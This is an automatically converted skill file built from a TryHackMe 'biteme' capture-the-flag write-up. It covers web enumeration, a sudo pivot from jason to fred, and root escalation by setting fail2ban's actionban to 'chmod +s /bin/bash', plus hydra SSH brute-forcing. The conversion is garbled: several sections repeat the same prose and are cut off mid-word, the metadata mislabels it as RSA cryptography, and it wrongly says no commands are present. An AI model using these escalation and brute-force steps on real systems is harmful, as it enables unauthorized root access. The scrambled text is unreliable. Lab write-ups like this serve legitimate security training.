---
id: challenge-biteme-28e68d
name: biteme
description: Welcome to my another writeup! In this TryHackMe biteme room, you'll learn: PHP file syntax highlighting, reviewing PHP source code to find logical vulnerability, writing custom python script to bruteforce MFA (Multi-Factor Authentication), Fail2Ban and more! Without further ado, let's dive in.
category: crypto
triggers: [biteme, rsa, tryhackme]
tools: [gobuster, dirb, python, file, john, hydra]
artifacts: [.txt, .conf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: siunam321-ctf-writeups-1e0294c7678c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# biteme

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-1e0294c7678c.json` (`TECH-9D3427181BF0C70D`)
**Source validation:** `imported`

## When to use

- biteme
- rsa
- TryHackMe

## Steps

### 1. Background

Stay out of my server! Difficulty: Medium Overall difficulty for me: Medium Initial foothold: Medium Privilege escalation: Easy

**Expected:** Start the machine and get the flags...

### 2. HTTP on Port 80

Let's enumerate hidden directory via gobuster first! Gobuster: In the above gobuster output, we can see that there is a /console/ directory: /console/: It's a login page. Let's try SQL injection to bypass authentication: Nope. It might not vulnerable to SQL injection. I also see that the login page is using securimage for captcha. /console/securimage/README.txt: We can try to searching public exploits for this securimage version. But no dice... However, in the View-Source of the /console/index.p Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 [...] /console (Status: 301) [Size: 312] [--> http://{target_ip}/console/] ... NAME: Securimage - A PHP class for creating captcha images and audio with many options. VERSION: 3.6.8 [...] ... AddType application/x-httpd-php-source .phps ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# echo "6a61736f6e5f746573745f6163636f756e74" | xxd -r -p jason_test_account ... ┌──(root🌸siun

### 3. HTTP on Port 80 (command 2)

Let's enumerate hidden directory via gobuster first! Gobuster: In the above gobuster output, we can see that there is a /console/ directory: /console/: It's a login page. Let's try SQL injection to bypass authentication: Nope. It might not vulnerable to SQL injection. I also see that the login page is using securimage for captcha. /console/securimage/README.txt: We can try to searching public exploits for this securimage version. But no dice... However, in the View-Source of the /console/index.p Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# searchsploit securimage ---------------------------------------------------------------------------------- --------------------------------- Exploit Title | Path ---------------------------------------------------------------------------------- --------------------------------- PHP Captcha / Securimage 2.0.2 - Authentication Bypass | php/webapps/17309.txt Securimage - 'example_form.php' Cross-Site Scripting | php/webapps/38509.txt

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 [...] /console (Status: 301) [Size: 312] [--> http://{target_ip}/console/] ... NAME: Securimage - A PHP class for creating captcha images and audio with many options. VERSION: 3.6.8 [...] ... AddType application/x-httpd-php-source .phps ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# echo "6a61736f6e5f746573745f6163636f756e74" | xxd -r -p jason_test_account ... ┌──(root🌸siun

### 4. HTTP on Port 80 (command 3)

Let's enumerate hidden directory via gobuster first! Gobuster: In the above gobuster output, we can see that there is a /console/ directory: /console/: It's a login page. Let's try SQL injection to bypass authentication: Nope. It might not vulnerable to SQL injection. I also see that the login page is using securimage for captcha. /console/securimage/README.txt: We can try to searching public exploits for this securimage version. But no dice... However, in the View-Source of the /console/index.p Documented artifact: function handleSubmit() { eval(function(p,a,c,k,e,r){e=function(c){return c.toString(a)};if(!''.replace(/^/,String)){while(c--)r[e(c)]=k[c]||e(c);k=[function(e){return r[e]}];e=function(){return'\\w+'};c=1};while(c--)if(k[c])p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c]);return p}('0.1(\'2\').3=\'4\';5.6(\'@7 8 9 a b c d e f g h i... j\');',20,20,'document|getElementById|clicked|value|yes|console|log|fred|I|turned|on|php|file|syntax|highlighting|for|you|to|review|jason'

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 [...] /console (Status: 301) [Size: 312] [--> http://{target_ip}/console/] ... NAME: Securimage - A PHP class for creating captcha images and audio with many options. VERSION: 3.6.8 [...] ... AddType application/x-httpd-php-source .phps ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# echo "6a61736f6e5f746573745f6163636f756e74" | xxd -r -p jason_test_account ... ┌──(root🌸siun

### 5. jason to fred

Sudo permission: In the sudo permission, we can execute any command as root, but it requires password. However, we can execute any command as user fred without password! (NOPASSWD) To do so, I'll: Spawn a bash shell as user fred: I'm fred! Documented artifact: jason@biteme:~$ sudo -l Matching Defaults entries for jason on biteme: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin User jason may run the following commands on biteme: (ALL : ALL) ALL (fred) NOPASSWD: ALL

**Expected:** jason@biteme:~$ sudo -u fred /bin/bash fred@biteme:~$ whoami;id fred uid=1001(fred) gid=1001(fred) groups=1001(fred)

### 6. fred to root

Sudo permission: User fred is able to run /bin/systemctl restart fail2ban as root without password, and we can gain root privilege from it Fail2ban is an intrusion prevention software framework. Written in the Python programming language, it is designed to prevent against brute-force attacks. It is able to run on POSIX systems that have an interface to a packet-control system or firewall installed locally, such as iptables or TCP Wrapper. (Source: Wikipedia) To do so, I'll: Find writable config Documented artifact: fred@biteme:~$ sudo -l Matching Defaults entries for fred on biteme: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin User fred may run the following commands on biteme: (root) NOPASSWD: /bin/systemctl restart fail2ban

**Expected:** fred@biteme:/etc/fail2ban/action.d$ cat iptables-multiport.conf [...] # Option: actionban # Notes.: command executed when banning an IP. Take care that the # command is executed with Fail2Ban user rights. # Tags: See jail.conf(5) man page # Values: CMD # actionban = -I f2b- 1 -s -j [...] ... fred@biteme:/etc/fail2ban/action.d$ sudo /bin/systemctl restart fail2ban ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# hydra -l anyuser -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS [...] ... fred@bite

### 7. fred to root (command 2)

Sudo permission: User fred is able to run /bin/systemctl restart fail2ban as root without password, and we can gain root privilege from it Fail2ban is an intrusion prevention software framework. Written in the Python programming language, it is designed to prevent against brute-force attacks. It is able to run on POSIX systems that have an interface to a packet-control system or firewall installed locally, such as iptables or TCP Wrapper. (Source: Wikipedia) To do so, I'll: Find writable config Documented artifact: fred@biteme:~$ find /etc -writable -ls 2>/dev/null 156253 4 drwxrwxrwx 2 root root 4096 Nov 13 2021 /etc/fail2ban/action.d 142010 4 -rw-r--r-- 1 fred root 1420 Nov 13 2021 /etc/fail2ban/action.d/iptables-multiport.conf

**Expected:** fred@biteme:/etc/fail2ban/action.d$ cat iptables-multiport.conf [...] # Option: actionban # Notes.: command executed when banning an IP. Take care that the # command is executed with Fail2Ban user rights. # Tags: See jail.conf(5) man page # Values: CMD # actionban = -I f2b- 1 -s -j [...] ... fred@biteme:/etc/fail2ban/action.d$ sudo /bin/systemctl restart fail2ban ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# hydra -l anyuser -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS [...] ... fred@bite

### 8. fred to root (command 3)

Sudo permission: User fred is able to run /bin/systemctl restart fail2ban as root without password, and we can gain root privilege from it Fail2ban is an intrusion prevention software framework. Written in the Python programming language, it is designed to prevent against brute-force attacks. It is able to run on POSIX systems that have an interface to a packet-control system or firewall installed locally, such as iptables or TCP Wrapper. (Source: Wikipedia) To do so, I'll: Find writable config Documented artifact: actionban = chmod +s /bin/bash

**Expected:** fred@biteme:/etc/fail2ban/action.d$ cat iptables-multiport.conf [...] # Option: actionban # Notes.: command executed when banning an IP. Take care that the # command is executed with Fail2Ban user rights. # Tags: See jail.conf(5) man page # Values: CMD # actionban = -I f2b- 1 -s -j [...] ... fred@biteme:/etc/fail2ban/action.d$ sudo /bin/systemctl restart fail2ban ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme] └─# hydra -l anyuser -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS [...] ... fred@bite

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
